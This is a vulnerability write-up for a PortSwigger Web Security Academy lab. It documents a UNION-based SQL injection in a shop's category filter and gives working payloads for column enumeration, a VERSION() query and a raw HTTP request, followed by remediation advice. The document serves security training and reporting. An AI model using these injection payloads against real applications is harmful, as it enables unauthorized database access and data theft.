# SQLI-004: SQL injection UNION attack retrieving database version (MySQL)

**Author:** Badal Singh
**Date:** 19/12/2026
**Environment:** PortSwigger Web Security Academy (intentionally vulnerable training environment)
**Lab:** SQL injection attack, querying the database type and version on MySQL and Microsoft

| Field | Value |
| ----- | ----- |
| Ref ID | SQLI-004 |
| Risk | Medium (based on demonstrated impact; see Impact) |
| Likelihood / exploitability | High. Unauthenticated, no special access, single-request payload, no filtering observed |
| CVSS 3.1 | 5.3, `AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` |
| Affected asset | `GET /filter?category=` on the shop application |
| WSTG | WSTG-INPV-05, Testing for SQL Injection (v4.2, section 4.7.5) |
| Other references | CWE-89, OWASP Top 10 A05:2025 (Injection) |

## Description

The `category` parameter is vulnerable to SQL injection and supports UNION-based attacks, allowing an attacker to append arbitrary `SELECT` statements to the application's own query and have the results rendered as if they were ordinary application content. The underlying query is most likely of this form:

```sql
SELECT name, description FROM products WHERE category = '<input>' AND released = 1
```

The column count was established first, using `ORDER BY`: `category=Gifts'+ORDER+BY+1--+-` and `ORDER BY 2` returned normally, while `ORDER BY 3` returned a database error, indicating the query selects exactly two columns. With that established, the following payload appends a `UNION SELECT` with two columns, calling MySQL's built-in `VERSION()` function, which returns the database version string:

```sql
SELECT name, description FROM products WHERE category = 'Gifts'
UNION SELECT VERSION(), NULL-- -' AND released = 1
```

## Steps to reproduce

1. Determine the column count using `ORDER BY`:
   - `/filter?category=Gifts'+ORDER+BY+1--+-` → normal response
   - `/filter?category=Gifts'+ORDER+BY+2--+-` → normal response
   - `/filter?category=Gifts'+ORDER+BY+3--+-` → database error, confirming the query returns exactly 2 columns
2. Request `/filter?category=Gifts'+UNION+SELECT+VERSION(),NULL--+-` (the `+` characters are URL-encoded spaces), placing the version string in the first of the two columns and `NULL` in the second.
3. The response renders an extra entry whose content is the MySQL version string, `8.0.42-0ubuntu0.20.04.1`, in place of a real field value. See Figure 1.

## Impact

An unauthenticated attacker can use the injection point to run arbitrary `SELECT` queries against the database and have the results returned in the application's normal response. Here, the demonstrated impact is disclosure of the database engine and version. This is low-sensitivity on its own, but it materially aids a real attack: knowing the exact backend (MySQL 8.0.42 on Ubuntu, in this case) lets an attacker pick the correct syntax for extracting other tables, such as querying `information_schema.tables` and `information_schema.columns` to enumerate schema and then `UNION SELECT` to pull data from a credentials or user table. That further extraction was not performed as part of this finding and would raise the risk rating if demonstrated.

## Evidence

![Figure 1: Burp Repeater request with the UNION payload calling VERSION(), and the response showing the MySQL version string returned in place of normal content (session cookie redacted)](evidence/sqli-lab4-exploit.png)

*Figure 1: Burp Repeater request with the payload, and the response showing the MySQL version string `8.0.42-0ubuntu0.20.04.1` returned in place of normal application content. Session cookie redacted.*

## Remediation

- **Primary fix:** use parameterized queries (prepared statements) for all database access, so that user input cannot alter the query structure or be used to inject additional `SELECT` statements.
- **Defense in depth:** suppress or generalize database error and version information in all application responses, apply least-privilege database accounts so the application cannot call version-disclosing functions needlessly, and disable verbose database errors in production.

## Additional resources

- OWASP WSTG: Testing for SQL Injection (WSTG-INPV-05)
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command
- PortSwigger Web Security Academy: SQL injection

## Raw request

Session cookie redacted.

```http
GET /filter?category=Gifts'+UNION+SELECT+VERSION(),NULL--+- HTTP/2
Host: 0ace00fe039a51e78163b65e00520021.web-security-academy.net
Cookie: session=[REDACTED]
Referer: https://0ace00fe039a51e78163b65e00520021.web-security-academy.net/filter?category=Gifts
```
